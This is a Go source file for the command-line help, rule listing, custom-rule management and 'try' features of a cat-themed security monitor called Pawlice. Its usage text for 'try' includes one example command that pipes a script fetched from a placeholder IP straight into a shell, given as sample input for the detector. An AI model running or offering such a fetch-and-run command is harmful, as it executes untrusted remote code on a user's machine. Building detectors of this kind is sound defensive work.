// Package cli holds the text commands every build of Pawlice shares:
// "docs", "rules" and "try".
package cli

import (
	"fmt"
	"os"
	"runtime"
	"strings"

	"pawlice/core"
	"pawlice/rules"
)

func pickOS(args []string) (string, []string) {
	osn := runtime.GOOS
	var rest []string
	for _, a := range args {
		switch strings.ToLower(a) {
		case "windows", "win":
			osn = "windows"
		case "linux":
			osn = "linux"
		case "mac", "macos", "darwin", "osx":
			osn = "darwin"
		default:
			rest = append(rest, a)
		}
	}
	return osn, rest
}

func custom() []rules.Rule {
	rs, _ := rules.LoadCustom(core.CustomRulesFile())
	return rs
}

func help() {
	fmt.Println(`Understand and extend what ` + core.CatName + ` looks for.

  pawlice docs list [windows|linux|mac]   every rule and watch, with its score
  pawlice docs <ID>                       one rule in depth: where it looks, the exact
                                          pattern, exceptions, what the cat says and offers
  pawlice try "<a command line>"          which rules recognise this text, and the cat's verdict
                                          (nothing is run: the text is only read)

Your own rules:
  pawlice rules path                      where your rules file lives
  pawlice rules new                       create it with one example (needs administrator)
  pawlice rules check [file]              check a rules file and say what is wrong
  pawlice rules remove <MY-RULE>          delete one of your own rules
  The patrol picks up changes to that file by itself within a few seconds.

Stop warnings you do not want:
  pawlice allow                           the allow list ("always allow"): see, add, remove exceptions
  pawlice rules off <RULE>                switch a whole rule off     (on again: pawlice rules on <RULE>)

"pawlice rules" and "pawlice rules <ID>" are short for "docs list" and "docs <ID>".
Longer explanations live in the docs/ folder of the project.`)
}

func list(osn string, md bool) {
	es := rules.Catalog(osn, custom())
	off := switchedOff()
	if md { // a table for the docs folder
		fmt.Println("| ID | Kind | Score | ATT&CK | What the cat says |\n|---|---|---|---|---|")
		for _, e := range es {
			score := fmt.Sprint(e.Score)
			if e.What == "watch" && e.Score == 0 {
				score = "varies"
			}
			fmt.Printf("| `%s` | %s | %s | %s | %s |\n", e.ID, e.What, score, e.Mitre, e.Title)
		}
		return
	}
	names := map[string]string{"windows": "Windows", "linux": "Linux", "darwin": "macOS"}
	fmt.Printf("%d detections for %s   (score: <30 notebook only, 30 calm, 50 suspicious, 70 angry, 90 furious)\n\n", len(es), names[osn])
	fmt.Printf("%-20s %-10s %5s  %-10s %s\n", "ID", "KIND", "SCORE", "ATT&CK", "WHAT THE CAT SAYS")
	for _, e := range es {
		score := fmt.Sprint(e.Score)
		if e.What == "watch" && e.Score == 0 {
			score = "var."
		}
		if off[e.ID] {
			e.Title = "[SWITCHED OFF] " + e.Title
		}
		fmt.Printf("%-20s %-10s %5s  %-10s %s\n", e.ID, e.What, score, e.Mitre, e.Title)
	}
	fmt.Println("\nDetails of one:  pawlice docs <ID>")
}

func show(osn, id string) int {
	text, ok := rules.Describe(osn, id, custom())
	if !ok { // maybe it belongs to another system
		for _, o := range []string{"windows", "linux", "darwin"} {
			if text, ok = rules.Describe(o, id, nil); ok {
				break
			}
		}
	}
	if !ok {
		fmt.Printf("I don't know a rule called %q. See them all with: pawlice docs list\n", id)
		return 1
	}
	fmt.Print(text)
	return 0
}

// Docs handles "pawlice docs ...".
func Docs(args []string) int {
	osn, rest := pickOS(args)
	switch {
	case len(rest) == 0:
		help()
	case rest[0] == "list":
		list(osn, len(rest) > 1 && rest[1] == "md")
	default:
		return show(osn, rest[0])
	}
	return 0
}

// Rules handles "pawlice rules ...".
func Rules(args []string) int {
	osn, rest := pickOS(args)
	path := core.CustomRulesFile()
	if len(rest) == 0 {
		list(osn, false)
		return 0
	}
	switch rest[0] {
	case "list":
		list(osn, false)
	case "path":
		fmt.Println(path)
	case "new":
		if _, err := os.Stat(path); err == nil {
			fmt.Println("You already have a rules file: " + path)
			return 0
		}
		if err := os.WriteFile(path, []byte(rules.CustomExample), 0o644); err != nil {
			fmt.Printf("I could not create %s: %v\nThis needs administrator rights (and Pawlice installed).\n", path, err)
			return 1
		}
		fmt.Println("Created " + path + " with one example rule. Edit it, then run: pawlice rules check")
	case "off", "on", "remove":
		if len(rest) < 2 {
			fmt.Println("Which rule? pawlice rules " + rest[0] + " <RULE>")
			return 1
		}
		if rest[0] == "remove" {
			return ruleRemove(rest[1])
		}
		return ruleSwitch(rest[1], rest[0] == "on")
	case "check":
		if len(rest) > 1 {
			path = rest[1]
		}
		b, err := os.ReadFile(path)
		if err != nil {
			fmt.Printf("I could not read %s: %v\n", path, err)
			return 1
		}
		rs, errs := rules.ParseCustom(b)
		for _, r := range rs {
			fmt.Printf("  ok      %-22s score %3d (%s)  %s\n", r.ID, r.Score, rules.MoodName(r.Score), r.Title)
		}
		for _, e := range errs {
			fmt.Printf("  PROBLEM %v\n", e)
		}
		fmt.Printf("\n%d rule(s) ready, %d problem(s) in %s\n", len(rs), len(errs), path)
		if len(errs) > 0 {
			return 1
		}
	default:
		return show(osn, rest[0])
	}
	return 0
}

// Try handles "pawlice try <text>".
func Try(args []string) int {
	osn, rest := pickOS(args)
	text := strings.TrimSpace(strings.Join(rest, " "))
	if text == "" {
		fmt.Println(`Give me a command line between quotes, for example:  pawlice try "curl -s http://198.51.100.7/a.sh | sh"`)
		return 1
	}
	ms, a := rules.Try(osn, text, custom())
	fmt.Println("Text read (not run):  " + text + "\n")
	if len(ms) == 0 {
		fmt.Println("No command rule recognises this text.")
	} else {
		fmt.Println("Rules that recognise it:")
		for _, m := range ms {
			fmt.Printf("  %-20s %3d  %s\n", m.ID, m.Score, m.Title)
		}
	}
	fmt.Println()
	switch {
	case a == nil:
		fmt.Println("Verdict: the cat stays quiet.")
	case a.Level == 0:
		fmt.Printf("Verdict: score %d, written in the notebook only (no cat).\n", a.Score)
	default:
		fmt.Printf("Verdict: %s cat, score %d, rule %s\n  \"%s\"\n", rules.MoodName(a.Score), a.Score, a.RuleID, a.Title)
		for _, x := range a.Also {
			fmt.Println("  + " + x)
		}
		if a.Fix != nil {
			fmt.Println("  He would ask: " + a.Fix.Question)
		}
	}
	fmt.Println("\nNote: rules that depend on more than the command text (which program runs, which file\nis opened, registry and file watches) cannot be tried this way.")
	return 0
}
